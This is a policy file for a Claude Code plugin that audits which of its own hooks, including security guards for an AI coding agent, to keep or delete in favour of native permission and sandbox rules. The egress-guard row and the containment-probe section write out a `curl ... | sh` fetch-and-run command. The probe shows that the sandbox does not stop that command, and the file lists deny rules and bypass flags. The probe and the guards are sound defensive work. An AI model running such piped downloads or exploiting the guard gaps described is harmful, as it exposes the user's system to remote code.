---

> 2026-12-08 hook cut: every KEEP row below that names a hook other than `pretool/guards`, the secret masker or the
> MCP redactor is history.

title: "CC-Native-First (Don't Drift From Claude Code)"
impact: HIGH
impactDescription: "Governs ork's relationship to Claude Code internals — every parallel mechanism is a maintenance tax; adoption is as much deletion as addition"
tags: [policy, claude-code, architecture, drift, cc-watch]
---

# CC-Native-First — Don't Drift From Claude Code

## Rule

**OrchestKit is a guest; Claude Code is the substrate.** Wherever CC ships a native
mechanism, ork relies on it instead of maintaining its own version. Every place ork
keeps a parallel implementation of something CC also does natively is a standing
liability, not an asset.

The correct response to a CC release is not only *"what can we adopt?"* — it is just
as much *"what can we now delete?"*. A healthy ork **shrinks** as CC matures.

## Why drift is expensive

A parallel mechanism costs you on three axes, **forever**:

| Axis | Cost |
|------|------|
| Maintenance tax | Every CC release can move the ground under your copy |
| Brittleness | Your version breaks on CC updates CC never told you about |
| Divergence | Your behavior silently diverges from what users expect from "real" Claude Code, eroding trust in the plugin |

A native mechanism costs **zero** on all three — Anthropic maintains it.

## A taxonomy of drift (ranked by danger)

| Type | Definition | Verdict |
|------|-----------|---------|
| **Shadow** | Parallel reimplementation of a mechanism CC owns | 🔴 Highest risk — actively fights CC's own evolution |
| **Wrap** | Thin layer that adds nothing but coupling | 🟠 Pure coupling once the native path exists |
| **Mirror** | Hand-maintained copy of CC *knowledge* (e.g. a changelog re-keyed as code) | 🟠 The need may be real; the *format* is drift |
| **Workaround** | Compensates for a real CC bug/gap | 🟡 Valid **only while the gap exists** — becomes drift the instant CC fixes it |

Danger order is **Shadow > Wrap > Mirror > Workaround**.

## The decision rule

For any ork mechanism `M` that overlaps a CC-native mechanism `N`:

```
Does M do something N cannot, that users actually need?
  ├─ NO  ............... DELETE M, rely on N.            (drift removed)
  ├─ YES, N does ~80% .. THIN M to the remaining delta.  (drift contained)
  └─ YES, orthogonal ... KEEP M, document why here.      (not drift)
```

A `KEEP` is only legitimate with a written justification — see the register below.

## When this triggers

Every CC release processed by the cc-watch pipeline runs the **subtraction pass**
alongside the adoption pass: for each new/changed native mechanism, ask which ork
mechanism it makes redundant. An adoption that only *adds* code without checking for
deletions is incomplete. This pairs with `cc-support-policy.md` — see "Adoption is
subtraction" there.

## Drift register (audit targets)

Mechanisms where ork overlaps a CC-native equivalent. Each must `DELETE`, `THIN`, or
carry a written `KEEP` justification.

> **Re-audited 2026-06-05 (#2217), adversarially verified.** The first-pass audit (by
> code-only agents) was **~60% wrong** — it inferred "redundant with CC" from surface
> overlap without checking CC runtime behavior or structural dependencies. Every "rely
> on native" verdict was re-tested with a CC-capability check **and** a read of the
> consuming code. Net real drift across all 5 surfaces: the goal-emitter (shipped #2219)
> and the version-matrix catalogue (shipped #2229). The other three are load-bearing
> KEEPs. The 2.1.178 subtraction pass (2026-06-17) added two more rows — both KEEP.

| ork mechanism | CC-native equivalent | Verdict (verified) |
|---------------|----------------------|--------------------|
| `lifecycle/session-registrar.ts` + `session-finalizer.ts` + `posttool/heartbeat.ts` (sessions.db) | `claude agents --json` liveness (2.1.161/162) | 🟢 **KEEP**, re-verified 2026-09-06 (#3353, PR #3943). `sessions` is the **enforced-FK parent** (`PRAGMA foreign_keys=ON`) of `skill_invocation`; `locks`/`settings_overrides`/`worktree_links` were dropped in migration 005 (0 rows ever, no writer), and `enter-registrar.ts` had already gone with #3315, so the two-phase-insert reason no longer exists. The earlier claim here that `last_heartbeat` is a dead column was wrong at HEAD: `session-registrar.ts` `sweep()` marks `running` rows `crashed` when `last_heartbeat < now - 24h`, and `isPeerLive()` falls back to it for rows with no messaging socket. `posttool/heartbeat.ts` is the only writer that moves the column after insert, so deleting it would reap live sessions older than a day (1 of 25 running rows on 2026-09-06). Both stay. |
| `stop/goal-convergence-emitter.ts` (M168 bridge) | CC owns `goal-current.json` | ✅ **DONE (#2219)** — genuine Shadow (read CC-owned state, re-wrote `goal-history.jsonl`, emitted `goal_converged` with zero consumers). Removed. The M140 trio it was confused with is independently KEEP (below). |
| `prompt/goal-tracker.ts` + `stop/goal-tracker.ts` + `lifecycle/goal-budget-guard.ts` (M140 trio) | native `/goal` (2.1.139+) | 🟢 **KEEP** — enforces hard per-session turn/token ceilings (`ORK_GOAL_MAX_TURNS_PER_SESSION`=30, `ORK_GOAL_MAX_TOKENS_PER_SESSION`=250k) native `/goal` lacks; `goal-budget-guard` writes a brake file `prompt/goal-tracker` reads to gate the next `/goal` via `continueOnBlock`. Orthogonal safety guarantee. |
| `notification/desktop.ts` + `unified-dispatcher.ts` + `entries/notification.ts` (osascript) | hook `terminalSequence` (2.1.141) | 🟢 **KEEP** — *original THIN overturned.* `terminalSequence` is a raw OSC escape, **terminal-emulator-dependent** (silent in Apple Terminal / VS Code / tmux), title+body only; CC has **no native OS-level notification**. `osascript`/`notify-send` reaches the OS notification center across **all** terminals with rich content (repo+branch+issue#). Irreplaceable. [#1847 → won't-do] |
| `lib/cc-version-matrix.ts` (41 lines / 2 constants — was 615 lines / 478 entries) | CC has **no** runtime capability API | ✅ **DONE (#2229)** — the THIN shipped: `hasFeature`/`getAvailableFeatures`/`getMissingFeatures` had **zero production call-sites** (only `cc-version-check.ts` + `generate-docs-data.js`, each reading a single scalar), so the 478-row catalogue collapsed to `MIN_CC_VERSION` + `LATEST_KNOWN_CC` + `compareCCVersions()`. `LATEST_KNOWN_CC` is now stamped from `shared/cc-support.json` by `stamp-cc-support.mjs` once per adoption cycle. [#2217 → #2229] |
| `lifecycle/cc-version-check.ts` | CC 2.1.163 `requiredMinimumVersion` | 🟢 **KEEP** — `requiredMinimumVersion` is **managed-settings-only** (admin/MDM, hard-blocks before plugins load); a publicly-distributed plugin's users **cannot** set it. ork's SessionStart floor-warning is the only below-floor notice they get. The matrix-derived *adoption nudge* (now a single `LATEST_KNOWN_CC` scalar) is orthogonal and stays. |
| `subagent-start/model-cost-advisor.ts` + `pretool/task/fable-spend-consent.ts` | CC 2.1.178 `Tool(param:value)` permission rules, e.g. `Agent(model:opus)` | 🟢 **KEEP** — *subtraction pass run for 2.1.178, adversarially verified.* `Tool(param:value)` is **static** allow/deny matching with no I/O. `model-cost-advisor` reads agent frontmatter at runtime, infers complexity, computes savings %, and warns when a pinned tier is excluded by `availableModels` (#2408 correctness check); `fable-spend-consent` issues an interactive `outputAsk()` consent prompt with an `ORK_FABLE_OK` env bypass. Neither is a static gate — a permission rule cannot run logic, output advisory context, or prompt the user. Orthogonal, not Shadow. |
| (none — no ork code) | CC 2.1.178 fix: MCP server-level specs (`mcp__server`, `mcp__*`) in subagent `disallowedTools` now enforced | ✅ **N/A** — subtraction pass found **no ork workaround** for the pre-2.1.178 bug (no agent used `mcp__*` in `disallowedTools`; `mcp-health-check.ts` only validates config, never restricts tools). Pure CC bug fix — nothing to retire. Agents may now rely on native `disallowedTools: [mcp__*]` to scope MCP in subagents. |

### The 2026-08-31 purge rows (#3835, operator-ordered, measured)

> Operator directive 2026-08-31: remove every diverging blocking hook fully, one push;
> PARTIAL losses accepted explicitly. Both audit gates below were run: the CC-capability
> checks are measurements (a zero-spend canary probe proved `permissions.deny` blocks a
> Bash `tool_use` under `--dangerously-skip-permissions` with no hooks loaded, control
> arm executing; the plugin-settings inertness is binary-proven: CC picks only
> `agent`/`subagentStatusLine`, so ork's shipped 26 deny rules never enforced), and the
> consumers were read, not grepped (dispatcher rosters, SECURITY_HOOKS registry,
> security-suite assertions). Full evidence: `docs/audits/hook-divergence-purge-2026-08-31.md`.
> Delivery constraint that ordered the PRs: a plugin cannot ship `permissions`, so the
> vehicle (#3836: consent-gated writer into the OPERATOR's scope + doctor audit + the
> REGRESSED tripwire probe in CI) lands before any deletion.

| ork mechanism | CC-native equivalent | Verdict (measured) |
|---------------|----------------------|--------------------|
| `agent/block-writes`, `ci-safety-check`, `deployment-safety-check`, `migration-safety-check` | none needed | 🔴 **DELETE**: already dead, reachable only via agent-frontmatter `hooks:`, which CC ignores (#3461). |
| `pretool/bash/compound-command-validator` | CC decomposes compound commands per segment (nine-release fix trail, latest 2.1.251) | 🔴 **DELETE**: Shadow of CC's own decomposition. |
| `pretool/bash/agent-browser-safety` | `sandbox.network.allowedDomains/deniedDomains` (OS-enforced, measured 403 + violations block) | 🔴 **DELETE**: robots/rate-limit opinion retires with it; loss accepted. |
| `network-egress-guard` ASK tier | sandbox network policy | 🔴 **DELETE**: already stood down behind an enforced sandbox (#3808); the tier goes entirely, the vehicle writes the allowlist. |
| `network-egress-guard` DENY tier | none | 🟢 **KEEP, measured 2026-09-06** (#3877 step 3, CC 2.1.263, headless arm): judges executing fetched bytes (`curl \| sh`); no network policy sees that. With `example.com` allowlisted and ork disabled, `curl https://example.com/nonexistent.sh \| sh` ran with no prompt, no denial and no `<sandbox_violations>` block; the bytes reached `sh`. The sandbox decides which hosts, never what happens to the bytes. Transcript below. |
| `pretool/cron-guard` | `deny: ["CronCreate"]` in the CI settings scope | 🔴 **DELETE**. |
| `pretool/bash/pre-commit-quality-runner` | `bin/git-hooks/pre-commit` | 🔴 **DELETE, rehomed**: the repo already ships git hooks. |
| `write-edit/file-guard` (both halves) | `Read()/Edit()/Write()` deny rules; a Read deny also hides from Glob/Grep (2.1.162, stronger) | 🔴 **DELETE**: rules delivered by the vehicle. |
| `read/credential-read-guard` | same `Read()` deny rules | 🔴 **DELETED 2026-08-31** (#3840, purge wave 3): the row read "DELETE after probe" until 2026-09-06; the probe was the vehicle's CI canary (`tests/ci/restricted-smoke/probe-permission-deny.sh`) plus doctor's audit, both green before the deletion landed. Stamped 2026-09-06 (#3877). |
| `pretool/bash/git-validator` | `Bash(git push --force*)` deny rules + origin branch protection | 🔴 **DELETE**: loss accepted, a rule cannot read the current branch. |
| `pretool/bash/dangerous-command-blocker` | operator-scope `Bash()` deny rules (payload carries all expressible patterns) | 🔴 **DELETE**: loss accepted, quote/heredoc scan views and the 3 SQL substrings are inexpressible as rules. |
| `agent/restrict-bash`, `task/team-size-gate` | agent `tools:` frontmatter + the `--restricted` CI lane (#3799) | 🔴 **DELETE**: loss accepted, deny-by-default allowlisting and the spawn counter go. |
| `posttool/content-secret-scanner`, `context-file-budget-guard`, MCP config validators, `elicitation-guard`, Stop tier, `fable-spend-consent` + `model-cost-advisor`, M140 goal trio, notification path, session spine | none matches written bytes / budgets / consent / OS notification / FK spine | 🟢 **KEEP**: unchanged from the rows above; none of these blocks a tool call CC also judges. |

### The 2026-09-06 containment probe (#3877 step 3, measured)

> Question: does CC itself stop executing bytes fetched from an ALLOWED host, so the
> `network-egress-guard` DENY tier is a shadow? Setup: CC 2.1.263, `claude -p
> --permission-mode auto`, cwd with no project settings, `--settings` carrying
> `enabledPlugins: {"ork-alpha@orchestkit": false}` and
> `sandbox.network.allowedDomains: ["example.com"]`; hq-ext and user-level hooks stayed on.
> Control: `curl -sS -m 8 -o /dev/null -w '%{http_code}' https://example.com/` printed `200`,
> `permission_denials: []`. Measurement: `curl -sS -m 8 https://example.com/nonexistent.sh | sh`
> ran; `sh` choked on the HTML body (`syntax error near unexpected token '<'`, exit 2),
> `permission_denials: []`, no `<sandbox_violations>` block, no prompt. Nothing intervened:
> the sandbox allowlist decided the host and nothing judged the pipe into `sh`. Verdict:
> KEEP the DENY tier. This is ONE measurement, the headless arm; the interactive arm in
> the #3877 recipe has not been run. If a later CC release intervenes, this row flips to
> DELETE via the #3836 writer and the guard goes with its tests. Raw JSON for both runs:
> `/tmp/claude-501/probe-3877/{control,fault}.json` on the operator's machine (tmp).

## Adopting a CC feature = often deleting ork code

When a CC release adds a native mechanism, frame the adoption **subtractively**:

| Additive frame (avoid) | Subtractive frame (prefer) |
|------------------------|----------------------------|
| "Use the new Stop `additionalContext`" | Retire the homegrown turn-continuation state machine it replaces |
| "Trust subshell-aware `if:` matching" | Delete any PreToolUse hook re-parsing Bash to gate the same commands |
| "Document `requiredMinimumVersion`" | But it is **managed-settings-only** (admin/MDM) — a public plugin's users can't set it, so it does **not** replace a user-facing floor warning (see surface 5). Don't delete the warning hook on its account. |

## Auditing this register — two mandatory gates

The first-pass audit of this register was ~60% wrong because it reasoned from the file
*under* audit alone. Before acting on any "rely on CC native / this is drift" verdict:

1. **CC-capability check.** Actively feature-detect what the native surface
   (`terminalSequence`, native `/goal`, `requiredMinimumVersion`, capability APIs) can
   and cannot do on the current CC version. Never infer parity from a one-line changelog
   claim — that is exactly how the notification THIN was wrong (terminalSequence is
   terminal-dependent) and the version-check DELETE was wrong (`requiredMinimumVersion`
   is managed-only).
2. **Read the consumer, don't grep it.** Trace actual imports, FK constraints, and
   call-sites *in the consuming function* — never the "used somewhere" heuristic. Reading
   `cc-version-check.ts` revealed its only need is a scalar; reading `enter-registrar.ts`
   revealed the `sessions` FK is load-bearing; a grep that matched the word "feature"
   falsely flagged `cc-file-adoption-issues.sh` as a matrix consumer.

A grep for call-sites **plus a read of the consuming function** beats any verdict reasoned
from the audited file alone.

## Reference

- Origin: `/ork:brainstorm` no-drift analysis, CC 2.1.163 adoption window (2026-06-05)
- Re-audited + adversarially verified: 2026-06-05 (#2217)
- Pairs with: `shared/rules/cc-support-policy.md`
- Notification migration #1847: closed won't-do (terminalSequence would degrade)
- Version matrix: `src/hooks/src/lib/cc-version-matrix.ts` (THIN shipped #2229 — now 2 stamped constants)
- 2.1.178 subtraction pass: 2026-06-17 (CC 2.1.177–179 adoption window) — `Tool(param:value)` + MCP `disallowedTools` both KEEP, 0 drift removable
